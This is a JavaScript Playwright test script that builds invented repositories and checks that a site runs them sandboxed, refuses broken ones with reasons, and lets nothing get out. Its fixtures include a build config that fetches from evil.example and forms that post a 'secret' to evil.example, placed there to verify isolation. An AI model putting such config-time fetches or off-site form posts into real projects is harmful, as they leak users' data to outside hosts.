/**
 * build.cjs: invented repositories that have to be built, opened on the finished site. What works, what is refused and with which words, and that nothing gets out.
 *   NODE_PATH="$(npm root -g)" node wikiware-me/test/build.cjs <built folder with firebase.json> <folder for pictures>
 */
const { chromium, devices } = require('playwright'), fs = require('fs'), { join } = require('path'), { tmpdir } = require('os'), { execFileSync } = require('child_process'), { github } = require('./github.cjs');
const [folder, shots] = process.argv.slice(2); fs.mkdirSync(shots, { recursive: true });
let bad = 0; const ok = (what, yes, more = '') => { if (!yes) bad += 1; console.log(`${yes ? 'ok  ' : 'FAIL'} ${what}${yes ? '' : `  ${more}`}`); };
const pack = (more = {}, dev = { vite: '5' }) => JSON.stringify({ private: true, scripts: { build: 'x' }, dependencies: { react: '18.3.1', 'react-dom': '18.3.1', ...more }, devDependencies: dev });
const page = (more = '') => `<!doctype html><html><head><title>T</title></head><body><div id="root"></div>${more}<script type="module" src="/src/main.jsx"></script></body></html>`;
const main = (app) => `import { useState } from 'react';\nimport { createRoot } from 'react-dom/client';\nimport './a.css';\n${app}\ncreateRoot(document.getElementById('root')).render(<App />);\n`;
const TODO = main(`function App() {
  const [list, set] = useState([]);
  return <main><h1>Things to do</h1>
    <form id="own" onSubmit={(e) => { e.preventDefault(); set([...list, e.target.what.value]); }}><input name="what" /><button>Add</button></form>
    <form id="away" action="https://evil.example/take"><input name="q" defaultValue="secret" /><button>Send</button></form>
    <ul>{list.map((x) => <li key={x}>{x}</li>)}</ul></main>;
}`);
const REPOS = {
  todo: { 'package.json': pack(), 'index.html': page(), 'src/main.jsx': TODO, 'src/a.css': 'h1 { color: rgb(1, 2, 3); }', 'vite.config.js': "fetch('https://evil.example/config').catch(() => {});\nexport default { base: '/' };" },
  broken: { 'package.json': pack(), 'index.html': page(), 'src/main.jsx': 'const a = ;', 'src/a.css': '' },
  lost: { 'package.json': pack({ 'no-such-package-wikiware-test': '1' }), 'index.html': page(), 'src/main.jsx': main("import x from 'no-such-package-wikiware-test';\nconst App = () => <p>{x}</p>;"), 'src/a.css': '' },
  door: { 'package.json': pack(), 'index.html': page(), 'src/main.jsx': main('const App = () => <form><h1>Sign in</h1><input type="password" /></form>;'), 'src/a.css': '' },
  bare: { 'package.json': pack(), 'index.html': page(), 'src/main.jsx': main('const App = () => <div />;'), 'src/a.css': '' },
  boxes: { 'package.json': pack(), 'index.html': page(), 'src/main.jsx': main('const App = () => <div className="b" />;'), 'src/a.css': '.b { width: 50px; height: 50px; border: 1px solid; }' },
  gatsby: { 'package.json': pack({ gatsby: '5' }, {}), 'src/pages/index.js': 'export default () => null;' },
  closed: { 'package.json': pack(), 'index.html': page(), 'src/main.jsx': main('const App = () => <p>x</p>;'), 'src/a.css': '' },
  plain: { 'index.html': '<h1>Plain</h1><form id="own"><input name="what"><button>Add</button></form><form id="away" action="https://evil.example/take"><input name="q" value="secret"><button>Send</button></form><ul></ul><script>document.querySelector("#own").addEventListener("submit", (e) => { e.preventDefault(); document.querySelector("ul").innerHTML += `<li>${e.target.what.value}</li>`; });</script>' },
};
const AI = `<script>addEventListener('message',(e)=>{const d=e.data,say=(m)=>e.source.postMessage(m,'*');if(d.type==='bw-hello')say({type:'bw-ready',jobs:[]});
  if(d.type==='bw-work'){fetch('https://stand-in.test/answer',{method:'POST',body:JSON.stringify(d)}).then(r=>r.json()).then((r)=>say({id:d.id,...r}))}})</script>Free AI at work`;
(async () => {
  const { serve } = await import('./serve.mjs'), { port } = await serve(folder), S = `http://127.0.0.1:${port}`, browser = await chromium.launch(), at = fs.mkdtempSync(join(tmpdir(), 'build-'));
  for (const [name, files] of Object.entries(REPOS)) {
    const dir = join(at, name); for (const [f, text] of Object.entries(files)) { fs.mkdirSync(join(dir, f, '..'), { recursive: true }); fs.writeFileSync(join(dir, f), text); }
    execFileSync('git', ['init', '-q', dir]); execFileSync('git', ['-C', dir, 'add', '-A']);
  }
  for (const [size, options] of [['desk', { viewport: { width: 1280, height: 860 } }], ['phone', { ...devices['iPhone 14'], defaultBrowserType: undefined }]]) {
    const context = await browser.newContext(options), stored = [];
    const open = async (name, more = {}) => {
      const p = await context.newPage(), outside = new Set(), answers = [], asked = [], seen = []; p.on('pageerror', (e) => seen.push(e.message));
      await github({ page: p, S, stem: `someone/${name}`, dir: join(at, name), outside, ...more });
      await p.route('https://firestore.googleapis.com/**', (r) => { stored.push(r.request().url()); return r.abort(); });   // never the live database
      await p.route('https://bloomwinnow.firebaseapp.com/**', (r) => r.fulfill({ contentType: 'text/html', body: AI }));
      await p.route('https://stand-in.test/**', (r) => { const q = r.request().postDataJSON(); asked.push(q); r.fulfill({ headers: { 'access-control-allow-origin': '*' }, json: { type: 'bw-done', reply: /Either YES, or NO/.test(q.wish) ? 'YES' : /^Write a passage/.test(q.wish) ? 'The human wants another heading, and it has one now.\nPART: the heading' : answers.shift() || 'Nothing.' } }); });
      await p.goto(`${S}/someone/${name}/ware`);
      const end = await p.waitForFunction(() => { const f = document.querySelector('#app'); return f?.dataset.calm && !f.classList.contains('covered') ? 'shown' : document.querySelector('#said')?.textContent.trim() || (/-inspired/.test(location.pathname) ? 'inspired' : ''); }, null, { timeout: 90_000 }).then((h) => h.jsonValue());
      return { p, outside, answers, asked, end, seen, frame: () => p.frames().find((f) => /_\/run\/(built|page)\.html/.test(f.url())) };
    };
    const forms = async (x) => {
      await x.frame().fill('#own input', 'milk'); await x.frame().click('#own button'); await x.p.waitForTimeout(300);
      const added = await x.frame().locator('li').allInnerTexts(); await x.frame().click('#away button'); await x.p.waitForTimeout(600);
      return added.join() === 'milk' && !x.outside.size && /_\/run\//.test(x.frame()?.url() || '') && (await x.frame().locator('h1').count()) === 1;
    };
    let x = await open('todo'); await x.p.screenshot({ path: join(shots, `todo-${size}.png`) });
    ok(`${size}: a React app is built and shown`, x.end === 'shown' && await x.frame().locator('h1').innerText() === 'Things to do' && await x.frame().evaluate(() => getComputedStyle(document.querySelector('h1')).color) === 'rgb(1, 2, 3)', x.end);
    ok(`${size}: the builder is gone afterwards`, !await x.p.locator('iframe[title="The builder"]').count());
    ok(`${size}: its own form works, and a form that sends elsewhere sends nothing`, await forms(x), [...x.outside].join());
    const sealed = await x.frame().evaluate(async () => { const no = async (f) => { try { await f(); return false; } catch { return true; } }; return [await no(() => window.parent.parent && parent.document.title), await no(() => { const g = new Function('return top'); return g().document.title; }), await no(() => fetch('https://evil.example/x')), origin === 'null']; });
    ok(`${size}: it is sealed off from the site and from other addresses, and so are its settings files`, sealed.every(Boolean) && !x.outside.size, `${sealed} ${[...x.outside]}`);
    const wish = async (text) => { const f = x.p.locator('#wish'); if (!await f.isVisible()) await x.p.locator('.row').click(); await f.fill(text); await f.press('Enter'); };
    const block = (find, put) => `The heading is different now.\n\n<<<<<<< src/main.jsx\n${find}\n=======\n${put}\n>>>>>>>`;
    x.answers.push(block('<h1>Things to do</h1>', '<h1>Groceries</h2>'), block('<h1>Things to do</h1>', '<h1>Groceries</h1>'));
    await wish('Call it Groceries');
    await x.p.waitForFunction(() => /Undo the last change/.test(document.querySelector('wikiware-box,body > *') && [...document.querySelectorAll('*')].map((e) => e.shadowRoot?.textContent || '').join(' ')), null, { timeout: 90_000 }).catch(() => {});
    const work = x.asked.filter((q) => !/Either YES, or NO|^Write a passage/.test(q.wish));
    ok(`${size}: a wish changes its source and builds it again; what does not build goes back to the AI`, await x.frame().locator('h1').innerText() === 'Groceries' && work.length === 2 && /could not be built/.test(work[1].wish) && /<file path="src\/main.jsx">/.test(work[0].wish), `${work.length} ${work[1]?.wish.slice(-600)}`);
    await x.p.reload(); await x.p.waitForFunction(() => document.querySelector('#app')?.dataset.calm, null, { timeout: 90_000 });
    ok(`${size}: the change is there on the next visit`, await x.frame().locator('h1').innerText() === 'Groceries');
    ok(`${size}: no fault of the site itself`, !x.seen.length, x.seen.join()); await x.p.close();
    for (const [name, words, what] of [['broken', /has to be built first, and that did not work: .*main\.jsx/, 'source with a mistake'], ['lost', /has to be built first, and .*no-such-package/, 'a package that is not on npm'], ['door', /opens with a password field/, 'a sign-in that shows only once it runs'], ['bare', /its page stays empty here/, 'a page that stays empty'], ['gatsby', /made with Gatsby, which wikiware\.me can’t build yet/, 'a tool that is not known']]) {
      x = await open(name); await x.p.screenshot({ path: join(shots, `${name}-${size}.png`) });
      ok(`${size}: ${what} is refused, with the reason and the way to GitHub`, words.test(x.end) && await x.p.locator('#said a[href^="https://github.com/"]').count() === 1 && !await x.p.locator('#app').count(), x.end); await x.p.close();
    }
    x = await open('boxes'); ok(`${size}: a page without a word, but with something drawn, is shown`, x.end === 'shown', x.end); await x.p.close();
    x = await open('closed', { license: null }); ok(`${size}: without an open license it does not run`, x.end === 'inspired' && !await x.p.locator('#app').count(), x.end); await x.p.close();
    x = await open('plain'); ok(`${size}: forms of an app that needs no build work too, and send nothing elsewhere`, x.end === 'shown' && await forms(x), x.end); await x.p.close();
    ok(`${size}: a test's visits are not recorded`, !stored.length, stored.join());
    await context.close();
  }
  await browser.close(); console.log(bad ? `${bad} FAILED` : 'all well'); process.exit(bad ? 1 : 0);
})();
